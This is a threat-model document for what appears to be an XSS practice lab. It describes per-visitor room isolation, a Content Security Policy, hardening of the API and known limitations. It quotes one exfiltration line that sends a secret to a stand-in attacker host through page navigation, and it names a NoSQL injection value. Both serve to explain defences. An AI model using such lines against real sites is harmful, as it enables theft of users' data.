# Threat model

Anyone on the internet can run arbitrary JavaScript on this page. That is the point. The design has two goals:

1. Injected code can only affect **the person who wrote it** (self-XSS), never other visitors.
2. The API and the database can't be abused: flooded with spam, used as free storage, or used to attack other people.

## Isolation between visitors

- **Per-visitor rooms.** On the first visit the browser generates a `crypto.randomUUID()` and stores it in `localStorage`. Every request sends it in an `X-Room-Id` header, and the API only reads or deletes comments from that room.
- **The room ID never appears in the URL.** If it did, an attacker could prepare a room with a malicious payload and send the link to a victim. Keeping it in `localStorage` makes rooms impossible to share.
- **No sign-up, no cookies, no sessions.** There is nothing for a payload to steal except the visitor's own room ID.
- **An escape hatch.** A payload can break the page for its author. Visiting `?reset` generates a new, empty room.

## Content Security Policy

The page *allows* inline scripts on purpose, otherwise the lab wouldn't work, but restricts where data can go:

```
default-src 'self'; script-src 'self' 'unsafe-inline'; connect-src 'self' <API_URL>;
img-src 'self' data:; form-action 'self'; frame-src 'none'; object-src 'none'; base-uri 'none'
```

A payload can run, but `fetch`, images and forms can't send data to an attacker's server. The advanced fake-login payload only logs what you type to the console, and the CSP is what would stop a real version from exfiltrating it that way.

The CSP does **not** block navigation. A payload can still run `location = "https://attacker.example/?data=" + secret` and carry data out in the URL. A directive for this (`navigate-to`) was proposed but never implemented by browsers, so this escape route remains.

The static site also sends these HTTP headers:

| Header | Purpose |
|---|---|
| `Content-Security-Policy: frame-ancestors 'none'` | No other site can load the page inside an iframe (prevents clickjacking) |
| `X-Content-Type-Options: nosniff` | The browser uses the declared content type instead of guessing it |
| `Referrer-Policy: strict-origin-when-cross-origin` | Other sites only receive the origin, not the full URL |

## API hardening

| Risk | Defense |
|---|---|
| NoSQL injection (`{"$ne": null}`) | zod only accepts strings, plus Mongoose `sanitizeFilter`; the one operator the code needs is wrapped in `mongoose.trusted()` |
| Spam and abuse | Rate limits per IP: 100 requests/min overall; for new comments, 5/min and 100/day, plus a global cap of 2000/day |
| Wrong client IP behind proxies | `trust proxy` set to the 3 hops measured in production (Cloudflare, load balancer, internal proxy), verified by sending a forged `X-Forwarded-For` header and checking it is ignored |
| Database growth | A TTL index deletes every comment after 7 days |

## Known limitations

- The rate limit counters live in memory. They reset when the API restarts and would not be shared across several instances; a shared store such as Redis would fix both.
- The room ID works like a bearer token, not real authentication. Anyone who obtains it can read **and write** to that room, which means they could plant a payload that runs when the owner opens the page. It can't be guessed (122 random bits) and it never appears in URLs; it only lives in the owner's `localStorage`, so getting it requires the owner to hand it over, for example by running a payload someone sent them. Storing it in an `HttpOnly` cookie would hide it from JavaScript, but that needs the API on the same site as the frontend.
